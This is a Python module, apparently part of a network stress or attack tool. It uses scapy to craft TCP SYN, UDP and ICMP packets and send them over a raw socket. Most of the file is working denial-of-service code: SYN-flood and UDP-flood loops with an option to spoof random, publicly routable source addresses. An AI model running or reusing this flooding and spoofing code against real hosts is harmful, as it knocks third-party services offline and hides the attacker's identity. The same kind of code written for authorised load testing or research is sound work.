import random
import socket
from typing import Any, ClassVar

import structlog

logger = structlog.get_logger(__name__)


def local_ip(destination: str) -> str:
    """Return the source address the kernel would use for ``destination``."""
    try:
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            probe.connect((destination, 9))
            return str(probe.getsockname()[0])
        finally:
            probe.close()
    except OSError:
        pass
    try:
        return socket.gethostbyname(socket.gethostname())
    except OSError:
        return "0.0.0.0"


class PacketCrafter:
    PACKET_AVAILABLE: ClassVar[bool] = False
    conf: ClassVar[Any] = None
    IP: ClassVar[Any] = None
    TCP: ClassVar[Any] = None
    UDP: ClassVar[Any] = None
    ICMP: ClassVar[Any] = None
    Raw: ClassVar[Any] = None
    Ether: ClassVar[Any] = None
    _socket: ClassVar[Any] = None

    @classmethod
    def init(cls) -> None:
        try:
            from scapy.all import ICMP, IP, TCP, UDP, Ether, Raw, conf

            cls.conf = conf
            cls.IP = IP
            cls.TCP = TCP
            cls.UDP = UDP
            cls.ICMP = ICMP
            cls.Raw = Raw
            cls.Ether = Ether
            cls.PACKET_AVAILABLE = True
            cls.conf.verb = 0
        except ImportError:
            logger.warning("scapy_not_available", message="Packet crafting disabled")
            cls.PACKET_AVAILABLE = False

    @classmethod
    def socket(cls) -> Any:
        """Return the persistent layer-3 socket (creating it on first use)."""
        if cls._socket is None:
            cls._socket = cls.conf.L3socket()
        return cls._socket

    @classmethod
    def craft_tcp_syn(cls, src_ip: str, dst_ip: str, src_port: int, dst_port: int) -> bytes | None:
        if not cls.PACKET_AVAILABLE:
            return None
        try:
            ip = cls.IP(src=src_ip, dst=dst_ip)
            tcp = cls.TCP(sport=src_port, dport=dst_port, flags="S", seq=random.randint(0, 4294967295))
            pkt = ip / tcp
            return bytes(pkt)
        except Exception as e:
            logger.debug("packet_craft_failed", error=str(e))
            return None

    @classmethod
    def craft_udp(cls, src_ip: str, dst_ip: str, src_port: int, dst_port: int, payload_size: int = 0) -> bytes | None:
        if not cls.PACKET_AVAILABLE:
            return None
        try:
            ip = cls.IP(src=src_ip, dst=dst_ip)
            udp = cls.UDP(sport=src_port, dport=dst_port)
            pkt = ip / udp
            if payload_size > 0:
                pkt = pkt / cls.Raw(load=b"\x00" * min(payload_size, 1400))
            return bytes(pkt)
        except Exception as e:
            logger.debug("packet_craft_failed", error=str(e))
            return None

    @classmethod
    def craft_icmp(cls, src_ip: str | None, dst_ip: str, payload_size: int = 0) -> bytes | None:
        if not cls.PACKET_AVAILABLE:
            return None
        try:
            ip = cls.IP(src=src_ip, dst=dst_ip) if src_ip else cls.IP(dst=dst_ip)
            icmp = cls.ICMP()
            pkt = ip / icmp
            if payload_size > 0:
                pkt = pkt / cls.Raw(load=b"\x00" * min(payload_size, 1400))
            return bytes(pkt)
        except Exception as e:
            logger.debug("packet_craft_failed", error=str(e))
            return None

    @classmethod
    def send_raw(cls, pkt: bytes) -> bool:
        if not cls.PACKET_AVAILABLE:
            return False
        try:
            cls.socket().send(cls.IP(pkt))
            return True
        except Exception as e:
            logger.debug("packet_send_failed", error=str(e))
            return False

    @classmethod
    def send_syn_flood(cls, dst_ip: str, dst_port: int, count: int = 1, spoof: bool = False) -> int:
        if not cls.PACKET_AVAILABLE:
            return 0
        source = local_ip(dst_ip)
        sent = 0
        for _ in range(count):
            src_ip = _random_ip() if spoof else source
            src_port = random.randint(1024, 65535)
            pkt = cls.craft_tcp_syn(src_ip, dst_ip, src_port, dst_port)
            if pkt and cls.send_raw(pkt):
                sent += 1
        return sent

    @classmethod
    def send_udp_flood(
        cls, dst_ip: str, dst_port: int, count: int = 1, payload_size: int = 0, spoof: bool = False
    ) -> int:
        if not cls.PACKET_AVAILABLE:
            return 0
        source = local_ip(dst_ip)
        sent = 0
        for _ in range(count):
            src_ip = _random_ip() if spoof else source
            src_port = random.randint(1024, 65535)
            pkt = cls.craft_udp(src_ip, dst_ip, src_port, dst_port, payload_size)
            if pkt and cls.send_raw(pkt):
                sent += 1
        return sent


def _random_ip() -> str:
    while True:
        ip = f"{random.randint(1, 255)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 255)}"
        if not ip.startswith(("127.", "10.", "172.16.", "192.168.")):
            return ip


PacketCrafter.init()
